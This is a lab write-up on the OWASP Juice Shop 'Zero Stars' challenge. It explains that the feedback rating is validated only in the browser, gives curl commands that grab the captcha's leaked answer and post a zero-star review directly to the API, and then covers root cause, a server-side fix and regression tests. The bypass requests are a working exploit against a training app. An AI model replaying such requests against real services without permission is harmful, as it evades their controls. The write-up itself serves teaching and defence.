# 5 — Missing server-side validation (zero-star review)

| | |
|---|---|
| **Target** | OWASP Juice Shop v17.1.1 — `http://localhost:3000` |
| **OWASP Top 10 (2021)** | A04:2021 — Insecure Design |
| **Juice Shop challenge** | Zero Stars (difficulty 1) |
| **Status** | Verified `solved` via `/api/Challenges` |

## Vulnerability

The feedback form enforces a minimum rating (1 star) **only in the browser**.
The API `POST /api/Feedbacks` accepts whatever rating it is given, so a client
that talks to the API directly can submit a `rating: 0` the UI would never
allow. The security control lives on the wrong side of the trust boundary.

## Exploitation

Get a captcha (the endpoint also returns its answer), then post feedback with
`rating: 0`, bypassing the front-end entirely:

```bash
CAP=$(curl -s http://localhost:3000/rest/captcha/)
CID=$(echo "$CAP" | python -c "import sys,json;print(json.load(sys.stdin)['captchaId'])")
ANS=$(echo "$CAP" | python -c "import sys,json;print(json.load(sys.stdin)['answer'])")

curl -s -X POST http://localhost:3000/api/Feedbacks \
  -H 'Content-Type: application/json' \
  --data "{\"comment\":\"test\",\"rating\":0,\"captchaId\":$CID,\"captcha\":\"$ANS\"}"
```

**Observed:** HTTP 201 with the created feedback showing `rating: 0`.

## Impact

On its own, a zero-star review is low severity — but it demonstrates a design
flaw: **client-side validation is treated as a security control.** The same
gap lets attackers bypass any browser-only rule (quantities, prices,
negative values, business limits), which can become high severity elsewhere.

## Root cause

Validation and business rules are implemented only in the UI; the server trusts
client input. (Also note the captcha endpoint leaking its own answer — a
separate weakness.)

## Fix

- Validate on the server: reject `rating` outside `1..5` with HTTP 400.
- Treat the browser as untrusted; mirror every business rule server-side.
- Never return the captcha answer to the client.

```js
if (!Number.isInteger(rating) || rating < 1 || rating > 5) {
  return res.status(400).json({ error: 'rating must be between 1 and 5' });
}
```

## Regression test idea

API-level tests posting `rating` values `0`, `-1`, `6`, and `"x"` directly to
`/api/Feedbacks`, each asserting **400** — independent of any front-end.
